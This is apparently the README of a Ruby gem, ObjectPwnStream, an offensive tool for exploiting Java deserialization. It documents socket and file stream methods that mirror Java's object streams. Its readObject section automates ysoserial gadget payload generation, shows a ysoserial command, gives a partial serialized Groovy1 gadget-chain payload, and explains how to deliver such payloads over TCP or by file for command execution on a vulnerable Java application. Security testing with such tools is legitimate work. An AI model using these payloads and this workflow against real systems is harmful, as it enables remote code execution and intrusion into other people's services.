# TCP Socket mode
require the gem in your script:
```ruby
require 'ObjectPwnStream'

ObjectPwnStream::VERSION
=> "0.2.1"
```
initialize `PwnStream` with your target host and port:
```ruby
pwnStream = ObjectPwnStream::PwnStream.new(host: "127.0.0.1", port: 9090)
=> #<ObjectPwnStream::PwnStream:0x00000225ca364fb0 @host="127.0.0.1", @port=9090>
```
you can also initialize `PwnStream` and connect to the target upon initialization, by setting `connect` optional parameter to `true` (default is `false`):
```ruby
pwnStream = ObjectPwnStream::PwnStream.new(host: "127.0.0.1", port: 9090, connect: true)
=>#<ObjectPwnStream::PwnStream:0x00000225c964a348
@host="127.0.0.1",
@instream=#<TCPSocket:fd 3, AF_INET, 127.0.0.1, 52490>,
@outstream=#<TCPSocket:fd 3, AF_INET, 127.0.0.1, 52490>,
@port=9090,
@socket=#<TCPSocket:fd 3, AF_INET, 127.0.0.1, 52490>> 
```
if you didn't set `connect` to `true` when initializing `PwnStream`, call `connect!` method, this just establishes a TCP connection and no further communication is done:
```ruby
pwnStream = ObjectPwnStream::PwnStream.new(host: "127.0.0.1", port: 9090)
=> #<ObjectPwnStream::PwnStream:0x00000225ca364fb0 @host="127.0.0.1", @port=9090>
pwnStream.connect!
=> #<TCPSocket:fd 4, AF_INET, 127.0.0.1, 64351> 
```
to this point the TCP connection is established, open the streams. this method will send and receive the stream magic header, it will raise `Errors::StreamHeaderError` if it recieves an invalid stream magic header, usually: (`0xACED0005`).
```ruby
pwnStream.open_streams!
```
now that the streams are opened, we can start reading data and objects:
```ruby
pwnStream.read_int(signed: false)
pwnStream.read_short(signed: true)
pwnStream.read_char
pwnStream.read_chars
pwnStream.read_byte
pwnStream.read_bytes
pwnStream.read_utf
pwnStream.read_boolean
pwnStream.read_float
pwnStream.read_double
pwnStream.read_long(signed: true)
pwnStream.read_object
```
and also writing:
```ruby
pwnStream.write_int(0xDEADBEEF)
pwnStream.write_short(0x1337)
pwnStream.write_char("A")
pwnStream.write_chars("ABCD")
pwnStream.write_byte("A")
pwnStream.write_bytes("ABCD")
pwnStream.write_utf("ABCD")
pwnStream.write_boolean(true)
pwnStream.write_float(1.22)
pwnStream.write_double(2.333333)
pwnStream.write_long(-123456)
```
the methods `read_int`, `read_short`, `read_long` have an optional parameter `signed` (default `false`), it should be set to `true` when the received number is a signed number (negative).

# FileInputStream mode
use this when the deserialization is read from a file.

require the gem in your script:
```ruby
require 'ObjectPwnStream'

ObjectPwnStream::VERSION
=> "0.2.1"
```
initialize `PwnStream` with a file path which the serialization will be written to:
```ruby
pwnStream = ObjectPwnStream::PwnStream.new(file_path: "/tmp/to_deserialize_file")
=> #<ObjectPwnStream::PwnStream:0x00000225ca37f018 @file_mode=true, @file_path="/tmp/to_deserialize_file">
```
then call `connect!` (or set `connect` to true when initializing `PwnStream`), this just open the file for reading and writing:
```ruby
pwnStream.connect!
```
open both streams if you need to read what output stream wrote to the file:
```ruby
pwnStream.open_streams!
```
or open only the output stream if you are only writing to the file and no reading will be done:
```ruby
pwnStream.open_output_stream!
```
next write the types to the files just like in the TCP mode:
```ruby
pwnStream.write_int(0x1337)
pwnStream.write_utf("PwnStr3am")
```
you can read what you just wrote (only if both streams are open e.i called `open_streams!` not `open_output_stream!`): 
```ruby
pwnStream.read_int
=> 4919
pwnStream.read_utf
=> "PwnStr3am"
```
the rest of the methods are used just like in TCP mode.
# Reset
for reset handling basically in TCP mode, if the server resets its output stream, the script will receive a magic byte which is meant to signal a reset.
to handle a reset signal (basically handling a `oos.reset()` call):
```ruby
pwnStream.handle_reset!
```
to signal a reset to the server:
```ruby
pwnStream.reset!
```
**TODO**: implicitly handle resets just like Java does.
# readObject()
this the part where you are writing a malicious serialized object either to a file (which later be consumed by a vulnerable Java application) or direcly via a TCP socket.
## ysoserial_generate!
the method `ysoserial_generate!` automates [ysoserial](https://github.com/frohoff/ysoserial) payload generation:
```ruby
def ysoserial_generate!(ysoserial_path, gadget, cmd, java_path: nil, encode: false, windows: false)
```
the options are used as follows:
- `ysoserial_path`: the [Ysoserial](https://github.com/frohoff/ysoserial) jar path.
- `gadget`: the gadget to be used (the first argument of [Ysoserial](https://github.com/frohoff/ysoserial).
- `cmd`: the command to be executed (the second argument of [Ysoserial](https://github.com/frohoff/ysoserial).
- `java_path`: the path of `java` binary, or else `java` command is assumed to be in `PATH`.
- `encode`: encode the command to bypass `java.lang.Runtime.exec()` problems (or use this [online encoder](https://www.bugku.net/runtime-exec-payloads/))
- `windows`: use this when `encode` is set to true, this indicates the OS of the target, as the encode function is OS dependent. 

## write_object
to send a serialized object to the target use `write_object`:
```ruby
def write_object(payload_path: nil, payload: nil, ysoserial: false)
```
this method has 3 options:
- `ysoserial`: use a serialized object from a previous `ysoserial_generate!` call.
- `payload_path`: use a file which contains a serialized object written either by [ysoserial](https://github.com/frohoff/ysoserial):
```bash
java -jar ./ysoserial.jar Groovy1 'calc' > /file/to/be/used/with/write_object
```
 or your Java code:
```java
new ObjectOutputStream(new FileOutputStream("/file/to/be/used/with/write_object")).writeObject(new MyGadget("calc"));
```
- `payload`: pass a serialized stream as a string.

### ysoserial: true
```ruby
pwnStream.ysoserial_generate!("../ysoserial.jar", "Groovy1", "gnome-calculator", encode: true, windows: false)
pwnStream.write_object(ysoserial: true)
```
### payload_path: "/file/to/be/used/with/write_object"
```ruby
pwnStream.write_object(payload_path: "/file/to/be/used/with/write_object")
```
### payload: "\xAC\xED\x00\x05"
```ruby
pwnStream.write_object(payload: "\xAC\xED\u0000\u0005sr\u00002sun.reflect.annotation.AnnotationInvocationHandlerU\xCA\xF5\u000F\u0015\xCB~\xA5\u0002\u0000\u0002L\u0000\fmemberValuest\u0000\u000FLjava/util/Map;L\u0000\u0004typet\u0000\u0011Ljava/lang/Class;xps}\u0000\u0000\u0000\u0001\u0000\rjava.util.Mapxr\u0000\u0017java.lang.reflect.Proxy\xE1'\xDA\xCC\u0010C\xCB\u0002\u0000\u0001L\u0000\u0001ht\u0000%Ljava/lang/reflect/InvocationHandler;xpsr\u0000,org.codehaus.groovy.runtime.ConvertedClosure\u0010#7\u0019\xF7\u0015\xDD\e\u0002\u0000\u0001L\u0000\nmethodNamet\u0000\u0012Ljava/lang/String;xr\u0000-org.codehaus.groovy.runtime.ConversionHandler\u0010#7")
```
# Custom writing and reading
you can access the underlaying TCP socket and file using `PwnStream#outstream` and `PwnStream#instream`.

in case of TCP mode both `outstream` and `instream` are the same and point to a `TCPSocket` object, in case of file mode `outstream` is a a write only stream to the file, and `instream` is a stream with read only access to the file.
```Ruby
# TCP mode
socket = pwnStream.instream # or pwnStream.outstream
socket.write("\xFF")
=> 1
socket.getbyte
=> 255

# File mode
pwnStream.outstream.putc("A")
=> "A"
pwnStream.instream.getc
=> "A"
```

# close!
use `PwnStream#close!` method to close the underlying socket or file handles. in TCP mode this is not recommended as usually the socket get closed before the deserialization process takes place.
```ruby
# TCP mode
pwnStream.write_object(ysoserial: true)
sleep 1 # without a sleep() call the socket will get closed before deserialization.
pwnStream.close!

# File mode
pwnStream.write_utf("AA")
pwnStream.close!
```

# List of methods

Of course every method of the noted above are just the equivalent of the Java's [ObjectInputStream](https://docs.oracle.com/javase/7/docs/api/java/io/ObjectInputStream.html) and [ObjectOutputStream](https://docs.oracle.com/javase/7/docs/api/java/io/ObjectOutputStream.html).


| **ObjectOutputStream** | **ObjectPwnStream** |
|--------------------|-----------------|
| `writeInt()`         | `read_int`        |
| `writeShort()`       | `read_short`      |
| `writeChar()`        | `read_char`       |
| `writeChars()`       | `read_chars`      |
| `writeByte()`        | `read_byte`       |
| `writeBytes()`       | `read_bytes`      |
| `writeUTF()`         | `read_utf`        |
| `writeBoolean()`     | `read_boolean`    |  
| `writeFloat()`       | `read_float`      |
| `writeDouble()`      | `read_double`     |
| `writeLong()`        | `read_long`       |
| `writeObject()`      | `read_object`     |

And:

| **ObjectInputStream**  | **ObjectPwnStream** |
|--------------------|-----------------|
| `readInt()`          | `write_int`      |
| `readShort()`        | `write_short`     |
| `readChar()`         | `write_char`      |
| `readChar()`*        | `write_chars`     |
| `readByte()`         | `write_byte`      |
| `readBytes()`        | `write_bytes`     |
| `readUTF()`          | `write_utf`       |
| `readBoolean()`      | `write_boolean`   |  
| `readFloat()`        | `write_float`     |
| `readDouble()`       | `write_double`    |
| `readLong()`         | `write_long`      |
| `readObject()`       | `write_object`    |

**\***: `ObjectInputStream` does not have a `readChars()` method, it assumes that the reader knows the size of the received chars array, the reading is done using `readChar()` times the received chars length.